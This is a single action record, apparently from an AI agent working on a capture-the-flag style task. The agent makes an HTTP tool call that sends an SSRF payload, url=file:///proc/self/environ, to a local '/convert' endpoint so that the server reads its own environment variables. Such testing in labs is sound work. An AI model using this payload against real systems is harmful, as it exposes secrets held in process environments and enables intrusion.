# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, fallback to sequential if batch fails","directly_call_identifier":"ssrf_flag_path_batch_enum","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=file:///proc/self/environ","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32838/convert"},"next_movements":[{"id":"ssrf_flag_path_enum","op":"done"}]}
```

